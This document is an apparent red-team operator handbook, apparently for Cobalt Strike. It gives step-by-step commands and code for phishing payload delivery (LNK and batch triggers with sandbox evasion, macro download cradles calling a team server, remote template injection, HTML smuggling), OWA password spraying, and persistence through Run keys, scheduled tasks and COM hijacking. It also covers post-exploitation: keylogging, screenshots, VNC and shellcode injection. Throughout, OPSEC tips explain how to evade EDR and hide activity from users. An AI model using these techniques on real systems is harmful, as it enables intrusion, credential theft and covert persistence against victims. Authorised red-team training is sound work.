#### OPSEC


- Drop payloads into standard program directories (`C:\ProgramData`) rather than temp or home folders — execution from user-writable temp paths raises EDR alerts.
- The embedded resource name must be prefixed with the project namespace (e.g. `MyDropper.http_x64.exe`).


### 4.9 Triggers


The trigger is the file the victim interacts with after extracting the container. It should require minimal user effort, ideally just a double-click.


#### 4.9.1 Batch Files


Batch files (`.bat`, `.cmd`, `.btm`) execute commands via `cmd.exe`. Use `@echo off` to suppress command output and append `> nul 2>&1` to commands that produce visible output.


- [ ] Create a basic batch trigger that runs the payload and opens a decoy

```bash
@echo off
start payload.exe
start decoy.pdf
exit
```

- [ ] Add sandbox evasion by detecting double-click vs command-line execution

```bash
@echo off
echo %cmdcmdline% | find /i "%~f0" || exit
start payload.exe
start decoy.pdf
exit
```


The sandbox evasion trick works because `%cmdcmdline%` contains the batch file path when double-clicked, but only `C:\Windows\System32\cmd.exe` when run from an existing shell. Automated sandboxes execute scripts programmatically, so the payload never fires.


#### 4.9.2 Shell Link (LNK)


Shell links (`.lnk`) are binary shortcut files whose extension is hidden in Explorer even with "show extensions" enabled. This lets filenames like `report.pdf.lnk` appear as `report.pdf`. Combined with a custom icon, LNK files are one of the most deceptive triggers.


- [ ] Create a LNK that runs a payload and opens a decoy

```powershell
$wsh = New-Object -ComObject WScript.Shell
$lnk = $wsh.CreateShortcut("C:\Payloads\trigger.pdf.lnk")
$lnk.TargetPath = "%COMSPEC%"
$lnk.Arguments = "/C start payload.exe && start decoy.pdf"
$lnk.IconLocation = "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe,13"
$lnk.Save()
```

- [ ] For an XLAM payload, copy the add-in to XLSTART and open a decoy spreadsheet

```powershell
$lnk.Arguments = "/C xcopy /H macros.xlam %APPDATA%\Microsoft\Excel\XLSTART\ && attrib -H %APPDATA%\Microsoft\Excel\XLSTART\macros.xlam && start sales.xlsx"
$lnk.IconLocation = "%ProgramFiles%\Microsoft Office\root\Office16\EXCEL.EXE,0"
$lnk.Save()
```


#### 4.9.3 Complete LNK Script


- [ ] Full LNK creation with payload, decoy, and custom icon

```powershell
$wsh = New-Object -ComObject WScript.Shell
$lnk = $wsh.CreateShortcut("C:\Payloads\trigger.pdf.lnk")
$lnk.TargetPath = "%COMSPEC%"
$lnk.Arguments = "/C start payload.exe && start decoy.pdf"
$lnk.IconLocation = "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe,13"
$lnk.Save()
```


#### 4.9.4 Microsoft Saved Console (MSC)


The **GrimResource** technique (discovered by Elastic) uses a crafted `.msc` file and an unpatched XSS flaw to trigger JavaScript via `mmc.exe`. Because MMC is an auto-elevating binary, a local admin victim gets a UAC prompt and the payload runs at high integrity.


- [ ] Create the VBScript payload wrapped in an XSL stylesheet

```xml
<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform"
  xmlns:ms="urn:schemas-microsoft-com:xslt"
  xmlns:user="placeholder" version="1.0">
  <output method="text"/>
  <ms:script implements-prefix="user" language="VBScript">
  <![CDATA[
    Set wshshell = CreateObject("WScript.Shell")
    wshshell.run "C:\\Windows\\System32\\cmd.exe"
  ]]></ms:script>
</stylesheet>
```

- [ ] URL-encode the payload (e.g. via CyberChef) and paste into line 105 of the MSC template

```bash
xsl.loadXML(unescape("<ENCODED SCRIPT HERE>"))
```

- [ ] Double-click the MSC file to trigger execution via `mmc.exe`.


### 4.10 Containers


Containers bundle trigger, payload, and decoy into a single deliverable file. The right container format can strip MotW from extracted files, hiding payloads with the hidden attribute, and simplifying delivery to a single download.


| Format | Native Support | MotW Propagation | Hidden Files |
| --- | --- | --- | --- |
| ISO / IMG | Yes (mount) | Not propagated to contents | Yes |
| ZIP | Yes (Explorer) | Propagated | No |
| WIM | Yes (DISM) | Not propagated | Yes |
| 7z / GZ / RAR | No (third-party) | Varies | Varies |


#### Methodology


- [ ] Pack a payload into an ISO using PackMyPayload

```bash
python3 PackMyPayload.py test.pdf test.iso
```

- [ ] Pack multiple files into an IMG with hidden attributes on the decoy and payload

```bash
python3 PackMyPayload.py -H decoy.xlsx,payload.xlam /mnt/c/Payloads/xlam /mnt/c/Payloads/xlam/package.img
```

- [ ] Verify MotW is stripped after mounting the container

```powershell
Get-Content -Stream Zone.Identifier .\extracted_file.pdf
```


#### OPSEC


- ISO/IMG mounting creates a visible drive letter in Explorer — use realistic volume labels.
- Hide all files except the trigger inside the container using the `-H` flag so the user only sees the LNK or BAT.


### 4.11 VBA Macros


**Visual Basic for Applications** (VBA) macros remain a viable payload mechanism when MotW is stripped by the container. Use `AutoOpen` to trigger execution when the document opens. Files with MotW will open in Protected View with macros disabled, so container-based MotW stripping or internal email delivery is required.


#### Methodology


- [ ] In Word, go to View > Macros > Create. Set "Macros in" to the current document and name it `AutoOpen`

```bash
Sub AutoOpen()
  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "powershell.exe -nop -w hidden -c ""IEX ((new-object net.webclient).downloadstring('http://teamserver/a'))"""
End Sub
```

- [ ] Remove metadata: File > Info > Inspect Document > Remove All next to Document Properties and Personal Information.
- [ ] Save as Word 97-2003 (`.doc`) format. The legacy format is more convincing than `.docm` and supports embedded macros.


#### OPSEC


- Documents attached directly to internal email do not carry MotW and skip Protected View entirely.
- Macro-enabled documents downloaded via browser will trigger both SmartScreen and Protected View unless MotW is stripped first.


### 4.12 Remote Template Injection


A benign `.docx` is sent to the victim. When opened, it fetches a remote template (`.dot`) containing a malicious macro. The initial document appears clean to static analysis since the macro payload lives on the attacker's server.


#### Methodology


- [ ] Create a macro-enabled Word 97-2003 Template (`.dot`) with your payload macro. Host it on your team server.
- [ ] Create a new `.docx` document with benign content. Open the archive with 7-Zip, navigate to `word/_rels/settings.xml.rels`, and modify the `Target` attribute to point to your hosted template

```xml
Target="http://teamserver.com/template.dot"
```

- [ ] Alternatively, automate the injection with remoteinjector.py

```bash
python3 remoteinjector.py -w http://teamserver.com/template.dot /mnt/c/Payloads/document.docx
```


#### OPSEC


- The template URL is visible in the XML — use a domain that blends with the pretext.
- The victim still sees a macro warning prompt when the remote template loads.


### 4.13 HTML Smuggling


**HTML smuggling** embeds base64-encoded file content directly in an HTML page and uses JavaScript to decode and trigger a browser download at runtime. Scanners only see HTML and JavaScript in transit, with no `application/octet-stream` content type or hardcoded download URLs.


#### Methodology


- [ ] Base64-encode your container file

```bash
base64 -w 0 package.iso > encoded.txt
```

- [ ] Embed the encoded content in an HTML smuggling template

```bash
<script>
function convertFromBase64(base64) {
  let binary_string = window.atob(base64);
  let len = binary_string.length;
  let bytes = new Uint8Array(len);
  for (let i = 0; i < len; i++) { bytes[i] = binary_string.charCodeAt(i); }
  return bytes.buffer;
}
function downloadFile() {
  const file = 'BASE64_CONTENT_HERE';
  const fileName = 'package.iso';
  let data = convertFromBase64(file);
  let blob = new Blob([data], {type: 'octet/stream'});
  const a = document.createElement('a');
  document.body.appendChild(a);
  a.style = 'display: none';
  const url = window.URL.createObjectURL(blob);
  a.href = url;
  a.download = fileName;
  a.click();
  window.URL.revokeObjectURL(url);
}
</script>
```

- [ ] Host the HTML page and deliver the URL to the victim. The browser downloads the file automatically on page load or button click.


Files downloaded via HTML smuggling still receive MotW from the browser, so pair this delivery method with a container that strips it (e.g. ISO or IMG). For additional obfuscation, use the Web Crypto API to AES-encrypt the embedded content and decrypt it in the JavaScript.


### 4.14 SVG Smuggling


**SVG smuggling** uses the same principle as HTML smuggling but packages the JavaScript inside an SVG file. Because SVG supports embedded `<script>` elements and browsers like Edge handle `.svg` as a default file type, standalone SVG files can act as payload containers that trigger a download when opened.


#### Methodology


- [ ] Embed the smuggling JavaScript inside an SVG file with valid SVG markup. Deliver the `.svg` file as an email attachment or download link.


### 4.15 Password Spraying


**Password spraying** tests a single common password against many accounts, avoiding lockout thresholds. Against Exchange OWA, a timing attack can first validate which usernames exist before spraying begins. Successful credentials enable internal phishing with higher trust and no MotW.


#### Methodology


- [ ] Import MailSniper and enumerate the target domain NetBIOS name

```powershell
Import-Module C:\Tools\MailSniper\MailSniper.ps1
Invoke-DomainHarvestOWA -ExchHostname mail.target.com
```

- [ ] Generate username permutations from harvested names

```bash
~/namemash.py names.txt > possible.txt
```

- [ ] Validate usernames via OWA timing attack

```powershell
Invoke-UsernameHarvestOWA -ExchHostname mail.target.com -Domain target.com -UserList .\possible.txt -OutFile .\valid.txt
```

- [ ] Spray a password against valid accounts

```powershell
Invoke-PasswordSprayOWA -ExchHostname mail.target.com -UserList .\valid.txt -Password [password]
```

- [ ] Download the Global Address List with valid credentials for further targeting

```powershell
Get-GlobalAddressList -ExchHostname mail.target.com -UserName target.com\jsmith -Password [password] -OutFile .\gal.txt
```


#### OPSEC


- Spray one password per lockout window to avoid triggering account lockout policies.
- MailSniper supports OWA, EWS, and EAS endpoints — choose whichever is exposed and least monitored.


### 4.16 Internal Phishing


With valid credentials from password spraying or credential theft, you can send phishing emails from a compromised internal mailbox. Internal emails carry higher trust, bypass external email gateway filtering, and files attached to internal emails do not receive MotW.


#### Methodology


- [ ] Log into OWA with compromised credentials.
- [ ] Search the mailbox for sensitive documents, credentials, or files that can be backdoored and re-sent.
- [ ] Compose a phishing email using an HTML template. Attach your payload or embed a link to a smuggling page.


#### OPSEC


- Sending from a compromised mailbox is logged in Exchange — limit volume and timing to match normal behavior.
- Delete sent items to reduce the chance the compromised user notices the activity.


## 5. Persistence


**Persistence** (MITRE TA0003) maintains access to a compromised system across reboots, logoffs, and other interruptions. Techniques modify system configuration so a payload re-executes on a predefined trigger. This chapter covers userland persistence only; elevated techniques appear in a separate chapter.


| Technique | MITRE ID | Trigger | Artifact |
| --- | --- | --- | --- |
| Registry Run Keys | T1547.001 | User logon | Registry value + EXE on disk |
| Startup Folder | T1547.001 | User logon | EXE or LNK in startup directory |
| Logon Script | T1037.001 | User logon | Registry value + EXE on disk |
| PowerShell Profile | T1546.013 | PowerShell session opened | `profile.ps1` on disk |
| Scheduled Tasks | T1053.005 | Configurable (time, logon, idle) | Task XML + EXE on disk |
| COM Hijacking | T1546.015 | COM object loaded | Registry key + DLL on disk |


### 5.1 Registry Run Keys


The Windows registry contains keys that auto-execute programs at user logon. Two keys exist under `HKCU`: `Run` persists across every reboot, while `RunOnce` self-deletes after its first execution.


| Key | Behavior |
| --- | --- |
| `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` | Executes every logon, persists indefinitely |
| `HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce` | Executes once, then auto-deletes |
| `HKLM\Software\Microsoft\Windows\CurrentVersion\Run` | Executes for any user logon (requires admin to write) |


A common misconception is that HKLM autoruns execute as SYSTEM. They do not. An HKLM autorun triggers when any user logs in but runs under that user's context.


#### Methodology


- [ ] Upload payload to a plausible directory and rename it

```bash
cd C:\Users\[user]\AppData\Local\Microsoft\WindowsApps
upload C:\Payloads\http_x64.exe
mv http_x64.exe updater.exe
```

- [ ] Write the Run key using `reg_set`

```powershell
reg_set HKCU Software\Microsoft\Windows\CurrentVersion\Run Updater REG_EXPAND_SZ %LOCALAPPDATA%\Microsoft\WindowsApps\updater.exe
```

- [ ] Verify the key was written correctly

```powershell
reg_query HKCU Software\Microsoft\Windows\CurrentVersion\Run Updater
```

- [ ] Clean up when no longer needed

```powershell
reg_delete HKCU Software\Microsoft\Windows\CurrentVersion\Run Updater
```


#### OPSEC


- Registry modifications generate event logs (Sysmon Event ID 13) — use inconspicuous value names and plausible file paths.
- Autorun entries are trivially enumerable by defenders via `Autoruns.exe` or `reg query` — blend with legitimate software naming conventions.
- Payload on disk is subject to AV scanning at write time and at execution — consider signed binaries or DLL side-loading.


### 5.2 Startup Folder


Files placed in the user's startup folder execute automatically at logon. The folder path is `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup`. Any executable, shortcut, or script dropped here will run under the user's context.


#### Methodology


- [ ] Upload payload directly to the startup folder

```bash
cd C:\Users\[user]\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
upload C:\Payloads\http_x64.exe
mv http_x64.exe updater.exe
```

- [ ] Delete the file when persistence is no longer needed

```bash
rm updater.exe
```


#### OPSEC


- Files in the startup folder are visible to the user if they browse to the directory — use a plausible filename.
- Dropping an unsigned EXE triggers Windows Defender scans — consider a signed loader or LNK shortcut pointing to a payload elsewhere.


### 5.3 Logon Script


The `HKCU\Environment` registry key stores user environment variables such as `%Path%` and `%TEMP%`. Adding a `UserInitMprLogonScript` value causes Windows to execute the specified program at every user logon. This technique is less well-known than Run keys and often evades basic autorun checks.


#### Methodology


- [ ] Ensure the payload is already staged on disk (see section 5.1).
- [ ] Set the logon script registry value

```powershell
reg_set HKCU Environment UserInitMprLogonScript REG_EXPAND_SZ %USERPROFILE%\AppData\Local\Microsoft\WindowsApps\updater.exe
```

- [ ] Clean up by deleting the value

```powershell
reg_delete HKCU Environment UserInitMprLogonScript
```


#### OPSEC


- The `Environment` key is not checked by many autorun scanners — this provides better stealth than standard Run keys.
- The script executes before the desktop loads, so the user may notice a delay if the payload blocks — use an asynchronous execution method.


### 5.4 PowerShell Profile


A **PowerShell profile** (`profile.ps1`) is a script that runs each time a user opens a PowerShell session. Developers use profiles to customize their shell environment. An attacker can create or modify a profile to execute arbitrary code whenever the target opens PowerShell.


| Profile Path | Scope |
| --- | --- |
| `$HOME\Documents\WindowsPowerShell\Profile.ps1` | Current user, Windows PowerShell |
| `$HOME\Documents\PowerShell\Profile.ps1` | Current user, PowerShell Core |


The profile script must not block, or the user will not receive a prompt until it finishes. Use `Start-Job` or similar to run the payload asynchronously.


#### Methodology


- [ ] Check if the profile directory exists; create it if missing

```bash
mkdir C:\Users\[user]\Documents\WindowsPowerShell
```

- [ ] Create the profile script with a non-blocking payload

```powershell
$_ = Start-Job -ScriptBlock { iex (new-object net.webclient).downloadstring("http://teamserver/a") }
```

- [ ] Upload the profile to the target

```bash
upload C:\Payloads\Profile.ps1
```

- [ ] Clean up by deleting the profile

```bash
rm Profile.ps1
```


#### OPSEC


- Only triggers when the user opens PowerShell — unreliable if the target rarely uses it.
- Script Block Logging (Event ID 4104) records the profile contents — the payload will be logged in plaintext if SBL is enabled.
- AMSI scans profile scripts at load time — obfuscation or a download cradle may be needed to bypass it.


### 5.5 Scheduled Tasks


The Windows Task Scheduler executes actions based on configurable triggers. Triggers include time-based schedules, user logon, system idle, and system events. Tasks are defined in XML format and can be created via BOFs or native tooling.


| Trigger Type | Use Case |
| --- | --- |
| `LogonTrigger` | Fires when a specific user logs in |
| `TimeTrigger` | Fires at a scheduled time (daily, weekly, hourly) |
| `IdleTrigger` | Fires when the system goes idle |
| `BootTrigger` | Fires at system startup (requires elevation) |
| `EventTrigger` | Fires on a specific Windows event |


#### Methodology


- [ ] Prepare the task XML definition (logon trigger example)

```xml
<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
      <UserId>[DOMAIN]\[user]</UserId>
    </LogonTrigger>
  </Triggers>
  <Principals>
    <Principal>
      <UserId>[DOMAIN]\[user]</UserId>
    </Principal>
  </Principals>
  <Settings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
  </Settings>
  <Actions>
    <Exec>
      <Command>%LOCALAPPDATA%\Microsoft\WindowsApps\updater.exe</Command>
    </Exec>
  </Actions>
</Task>
```

- [ ] Create the scheduled task using the `schtaskscreate` BOF (file dialog selects the XML)

```bash
schtaskscreate \Updater XML CREATE
```

- [ ] Delete the task when no longer needed

```bash
schtasksdelete \Updater
```


#### OPSEC


- Task creation generates Event ID 4698 (Security) and Event ID 106 (Task Scheduler Operational) — use a plausible task name in a subfolder.
- Scheduled tasks are visible in `taskschd.msc` and via `schtasks /query` — defenders routinely audit these.
- XML-based creation via BOF avoids spawning `schtasks.exe`, which reduces command-line logging artifacts.


### 5.6 COM Hijacking


The **Component Object Model** (COM) is an interoperability standard that allows applications to reuse shared libraries. Each COM object is identified by a **CLSID** (a GUID) stored in the registry, with an `InProcServer32` or `LocalServer32` subkey pointing to the implementing DLL or EXE. COM hijacking substitutes a legitimate COM reference with a malicious one so an application loads attacker-controlled code instead.


| Registry Hive | Scope | Priority |
| --- | --- | --- |
| `HKCU\Software\Classes\CLSID` | Current user | Higher (checked first) |
| `HKLM\Software\Classes\CLSID` | All users | Lower (fallback) |


If a CLSID exists only in HKLM, writing a matching entry in HKCU causes the user-level entry to take precedence. The original application loads the attacker's DLL transparently. Alternatively, if a COM entry references a file that no longer exists on disk (a "phantom" COM object), an attacker can place a DLL at that path.


#### 5.6.1 Hunting for Hijackable CLSIDs


Use Process Monitor (procmon) to find abandoned COM references in real time. Apply the following filters:


| Filter | Value |
| --- | --- |
| Operation | `RegOpenKey` |
| Path contains | `InprocServer32` or `LocalServer32` |
| Result | `NAME NOT FOUND` |


Perform this analysis in a lab VM that replicates the target environment. Interact with the system (open menus, launch applications) to generate COM load events. Pay attention to load frequency: hijacking a CLSID that fires every few seconds will spawn excessive callbacks and destabilize the host.


The `MsCtfMonitor` task (CLSID `{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}`) triggers at user logon and is a well-known hijack candidate.


#### Methodology


- [ ] Enumerate scheduled tasks with COM Custom Triggers running as Users

```powershell
$Tasks = Get-ScheduledTask
foreach ($Task in $Tasks) {
  if ($Task.Actions.ClassId -ne $null) {
    if ($Task.Triggers.Enabled -eq $true) {
      if ($Task.Principal.GroupId -eq "Users") {
        Write-Host "Task:" $Task.TaskName
        Write-Host "CLSID:" $Task.Actions.ClassId
      }
    }
  }
}
```


#### 5.6.2 Exploitation


- [ ] Verify the target CLSID exists in HKLM but not HKCU

```powershell
Get-Item -Path "HKLM:\Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}\InprocServer32"
Get-Item -Path "HKCU:\Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}\InprocServer32"
```

- [ ] Create the HKCU registry entries pointing to the payload DLL

```powershell
New-Item -Path "HKCU:Software\Classes\CLSID" -Name "{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}"
New-Item -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}" -Name "InprocServer32" -Value "C:\Payloads\http_x64.dll"
New-ItemProperty -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}\InprocServer32" -Name "ThreadingModel" -Value "Both"
```

- [ ] Trigger the hijack by logging out and back in (or wait for the COM object to load naturally).
- [ ] Clean up by removing the HKCU registry entries and deleting the DLL

```powershell
Remove-Item -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}" -Recurse
```


#### OPSEC


- COM hijacks do not appear in standard autorun checks unless the defender specifically enumerates `HKCU\Software\Classes\CLSID` — this makes them stealthier than Run keys.
- Hijacking a high-frequency CLSID spawns repeated callbacks and may crash the host — always profile load frequency in a lab first.
- The DLL must export `DllGetClassObject` or proxy to the original COM server to avoid breaking application functionality.
- Sysmon Event ID 13 (registry value set) captures the hijack if monitoring covers `HKCU\Software\Classes\CLSID`.


## 6. Post-Exploitation


Post-exploitation begins immediately after gaining initial access. The operator must map the host, locate objectives, identify privileged users, and plan a path forward; all without triggering defensive controls. This chapter covers situational awareness, command execution patterns, session management, host reconnaissance primitives, and data hunting.


### 6.1 Situational Awareness


Situational awareness is the first phase after landing a Beacon. The goal is to profile the host and its environment before performing any further actions.


| Question | Why It Matters |
| --- | --- |
| What defensive products are running? | AV/EDR determines which tools and techniques are safe to use. |
| Which users are logged in? | Identifies token theft and impersonation opportunities. |
| What privileges does the current user hold? | Determines whether privilege escalation is needed. |
| Are there mapped drives or interesting shares? | Reveals data exfiltration paths and lateral movement targets. |
| What .NET and PowerShell versions are installed? | Dictates payload compatibility and AMSI bypass requirements. |
| What local security policies apply? | UAC hardening, SMB signing, and credential guard affect technique selection. |


#### Methodology


- [ ] Identify the current user and hostname

```bash
whoami /all
hostname
```

- [ ] List running processes to identify security products

```bash
ps
```

- [ ] Enumerate logged-in users

```bash
net logons
```

- [ ] Check local group memberships

```bash
run net localgroup Administrators
```

- [ ] Enumerate network shares and mapped drives

```bash
net share
drives
```

- [ ] Check installed .NET and PowerShell versions

```powershell
reg query "HKLM\SOFTWARE\Microsoft\NET Framework Setup\NDP" /s
$PSVersionTable
```


### 6.2 Command Behavior


Every Beacon command falls into a category that determines its detection surface. Understanding these categories helps operators choose the safest primitive for a given situation.


| Category | Behavior | Examples |
| --- | --- | --- |
| Configuration | Changes a runtime setting in Beacon memory. No code execution. | `sleep`, `spawnto`, `jobs`, `ppid` |
| API-only | Calls Win32 APIs directly from the Beacon process. Most benign operational commands. | `cd`, `cp`, `ls`, `mv`, `ps`, `pwd`, `rm`, `upload` |
| Inline Execute (BOF) | Loads a compiled object file into Beacon memory. No new process. If the BOF crashes, Beacon dies. | `dllload`, `getsystem`, `timestomp`, `inline-execute` |
| Fork & Run (spawn) | Spawns a temporary process via `spawnto`, injects a reflective DLL, reads output over a named pipe. | `execute-assembly`, `powerpick` |
| Fork & Run (explicit) | Injects a reflective DLL into an existing process. Useful for running under another user context. | `psinject`, `keylogger [pid] [arch]` |


Commands that accept `[pid]` and `[arch]` arguments support the explicit variant. Commands without those arguments use the spawn variant.


| Variant | Syntax | Example |
| --- | --- | --- |
| Spawn | `mimikatz [module::command] ` | `mimikatz sekurlsa::logonpasswords` |
| Explicit | `mimikatz [pid] [arch] [module::command] ` | `mimikatz 1234 x64 sekurlsa::logonpasswords` |


#### OPSEC


- Fork & run creates a new process and performs cross-process injection; both generate telemetry (process creation, remote thread, named pipe). Prefer BOF or API-only alternatives when available.
- The explicit variant avoids spawning a new process but still injects into a remote one. Use it against processes you own to reduce suspicion.
- A crashing BOF kills the entire Beacon. Test BOFs in a lab before running on production targets.


### 6.3 Session Passing


Session passing spawns new Beacon sessions from existing ones. A common pattern is to maintain a slow DNS Beacon as a lifeline while spawning an HTTP Beacon for active post-exploitation work.


#### Methodology


- [ ] Spawn a new Beacon on a different listener

```bash
spawn x64 http
```

- [ ] Spawn a Beacon as another user with plaintext credentials

```bash
spawnas DOMAIN\user password listener
```

- [ ] If `spawnas` returns error 267, change the working directory first

```bash
cd C:\
spawnas DOMAIN\user password listener
```

- [ ] Inject arbitrary shellcode into a new process with `shspawn`

```bash
shspawn x64 C:\Payloads\payload.bin
```

- [ ] Inject shellcode into an existing process with `shinject`

```bash
shinject [pid] x64 C:\Payloads\payload.bin
```


#### 6.3.1 Foreign Listeners


A **foreign listener** stages Meterpreter HTTP/HTTPS implants from Beacon. It only supports x86 staged payloads. Configure the listener host and port to match the MSF multi/handler.


- [ ] Start a Meterpreter handler (must use staged `reverse_http`)

```bash
msfconsole -q
use exploit/multi/handler
set payload windows/meterpreter/reverse_http
set LHOST eth0
set LPORT 8080
run
```

- [ ] Create a Foreign HTTP listener in Cobalt Strike matching the handler host and port
- [ ] Spawn a Meterpreter session from Beacon

```bash
spawn x86 msf
```


#### OPSEC


- `spawnas` fails from a SYSTEM context; use `make_token` instead to create a token with the target credentials.
- Foreign listeners only support x86 staged payloads. For x64 or stageless, generate raw shellcode with `msfvenom` and inject with `shspawn`/`shinject`.
- Every `spawn` creates a new process. Batch session passes during expected activity windows.


### 6.4 File System


File system interaction is one of the most basic enumeration primitives. Beacon provides API-only commands for directory listing, navigation, and file management that avoid spawning `cmd.exe`.


| Command | Description |
| --- | --- |
| `ls` | List files in current or specified directory |
| `cd [path]` | Change working directory (absolute or relative) |
| `pwd` | Print current working directory |
| `drives` | List available drives on the host |
| `cp [src] [dst]` | Copy a file |
| `mv [src] [dst]` | Move a file |
| `rm [path]` | Remove a file or directory |
| `upload [file]` | Upload a file from operator machine to target |


#### Methodology


- [ ] List the root directory

```bash
ls C:\
```

- [ ] Enumerate user home directories

```bash
ls C:\Users
```

- [ ] Check for additional drives

```bash
drives
```

- [ ] Open the graphical file browser for interactive exploration

```bash
file_browser
```


The **file browser** GUI can also be opened via right-click on a Beacon and selecting Explore > File Browser. Greyed-out directories have not been listed yet. Double-click to drill down. Closing the tab discards all cached data.


### 6.5 Downloading Files


File downloads are transferred over the C2 channel. Download speed depends on the protocol (HTTP is faster than DNS A records) and the Beacon sleep time.


#### Methodology


- [ ] Download a file from the target

```bash
download C:\Users\victim\Desktop\secrets.txt
```

- [ ] Check in-progress downloads

```bash
downloads
```

- [ ] Cancel a running download

```bash
cancel [download_id]
```

- [ ] Sync downloaded files to your local machine via View > Downloads > Sync Files


#### OPSEC


- Large file downloads over slow channels (DNS) take a long time and generate sustained traffic patterns. Use an HTTP Beacon for bulk transfers.
- Downloaded files land on the team server first, not the operator workstation. Sync manually via the UI.


### 6.6 Processes


The `ps` command lists running processes with PID, parent PID, architecture, session ID, and owning user. Output is ordered by PID with child processes indented under parents. Running in medium integrity limits visibility to processes owned by the current user.


#### Methodology


- [ ] List all running processes

```bash
ps
```

- [ ] Open the graphical process browser

```bash
process_browser
```


Look for defensive products in the process list: `MsMpEng.exe` (Defender), `Sysmon64.exe`, `elastic-agent.exe`, `elastic-endpoint.exe`, `CrowdStrike` processes, and custom EDR agents.


### 6.7 User Sessions


Users logged into the current machine may hold higher domain privileges. Identifying them early helps prioritize lateral movement targets.


#### Methodology


- [ ] List logon sessions on the current host

```bash
net logons
```


### 6.8 Keylogger


The keylogger captures keystrokes from the user who owns the target process. Output goes to View > Keystrokes (not the Beacon console). It runs as a long-term job.


#### Methodology


- [ ] Start a keylogger in a new spawned process

```bash
keylogger
```

- [ ] Inject the keylogger into a specific process (captures that user's keystrokes)

```bash
keylogger [pid] [x86|x64]
```

- [ ] List active jobs and kill the keylogger when done

```bash
jobs
jobkill [JID]
```


#### OPSEC


- The spawn variant creates a temporary process; visible in process listings. Prefer the explicit variant to inject into an existing user-owned process.
- Keylogger output accumulates on the team server. Delete entries after review to limit exposure.


### 6.9 Clipboard


The `clipboard` command captures text currently on the user's clipboard. This is a one-off command (not a job) that dumps output directly to the Beacon console. Effective for grabbing credentials from password managers that use copy/paste.


#### Methodology


- [ ] Read the current clipboard contents

```bash
clipboard
```


### 6.10 Registry


Beacon can query the local registry to read security policies, installed software, persistence mechanisms, and configuration data. The `reg` command supports both broad enumeration and targeted value reads.


| Subcommand | Description |
| --- | --- |
| `reg query [x86\|x64] [root\path]` | List all subkeys and values at the path |
| `reg queryv [x86\|x64] [root\path] [key]` | Read a specific value |


Supported root keys: `HKLM`, `HKCR`, `HKCC`, `HKCU`, `HKU`. Specify `x86` or `x64` to force a specific registry view.


#### Methodology


- [ ] Check UAC and local policy settings

```bash
reg query x64 HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System
```

- [ ] Read a specific policy value

```bash
reg queryv x64 HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System ConsentPromptBehaviorAdmin
```

- [ ] Check for `LocalAccountTokenFilterPolicy` (required for pass-the-hash with local admins)

```bash
reg queryv x64 HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System LocalAccountTokenFilterPolicy
```


### 6.11 Screenshots


Screenshots reveal what the user is working on; applications, documents, shortcuts, and internal systems. Beacon offers three methods with different trade-offs.


| Command | Behavior | Notes |
| --- | --- | --- |
| `printscreen` | Sends a PrintScr keypress, grabs from clipboard, clears clipboard after | Destructive to clipboard. Use sparingly. |
| `screenshot` | Uses a post-ex DLL to capture the screen directly. One-shot. | No clipboard interference. |
| `screenwatch` | Continuous screenshots at each Beacon check-in. Idles at 3-min intervals. | Long-running job. Kill with `jobkill`. |


All variants support both spawn (`screenshot`) and explicit (`screenshot [pid] [x86|x64]`) modes. Output is sent to View > Screenshots.


#### Methodology


- [ ] Take a single screenshot

```bash
screenshot
```

- [ ] Start continuous screenshots (frequency equals sleep time)

```bash
screenwatch
```

- [ ] Adjust screenshot frequency by changing sleep

```bash
sleep 5
```

- [ ] Stop the screenwatch job

```bash
jobs
jobkill [JID]
```


### 6.12 VNC


Cobalt Strike injects a reflective VNC server DLL to provide real-time remote desktop access. A reverse port forward tunnels VNC traffic back through Beacon to the team server. The session starts in view-only mode; operators can take keyboard and mouse control via buttons in the VNC tab.


#### Methodology


- [ ] Start a VNC session (spawn variant)

```bash
desktop high
```

- [ ] Start VNC in a specific process (explicit variant)

```bash
desktop [pid] [x86|x64] high
```


#### OPSEC


- VNC creates a reverse port forward binding on a local port; visible via `netstat`.
- Closing the VNC tab automatically tears down the port bindings.
- High-quality mode generates more network traffic. Use `low` over slow channels.


### 6.13 Execution Commands


The `shell` and `run` commands execute arbitrary programs on the target. Both return output but differ in execution method.


| Command | Execution Method | Use Case |
| --- | --- | --- |
| `shell [cmd] [args]` | Executes via `cmd.exe /c` | Built-in commands like `dir`, `type`, pipe operators |
| `run [program] [args]` | Executes the program directly (no `cmd.exe`) | Standalone executables in `%PATH%` |


Commands like `dir` only exist inside `cmd.exe` and require `shell`. Programs like `whoami.exe` work with either command.


#### OPSEC


- Both commands spawn child processes; generating process creation events. Prefer API-only Beacon alternatives: `ls` over `dir`, `getuid` over `whoami`.
- `shell` spawns `cmd.exe` as an additional child process, doubling the telemetry. Use `run` when possible.


### 6.14 Executing Custom Tools


Beacon supports in-memory execution of PowerShell scripts, .NET assemblies, and BOFs. This avoids dropping files to disk and gives operators broad flexibility to bring external tooling into the engagement.


#### 6.14.1 PowerShell Execution


| Command | Behavior |
| --- | --- |
| `powershell [cmd]` | Runs via `powershell.exe` with `-EncodedCommand`. Generates `powershell.exe` process creation events. |
| `powerpick [cmd]` | Unmanaged PowerShell (no `powershell.exe`). Fork & run; spawns `spawnto`, injects DLL, reads output via named pipe. |
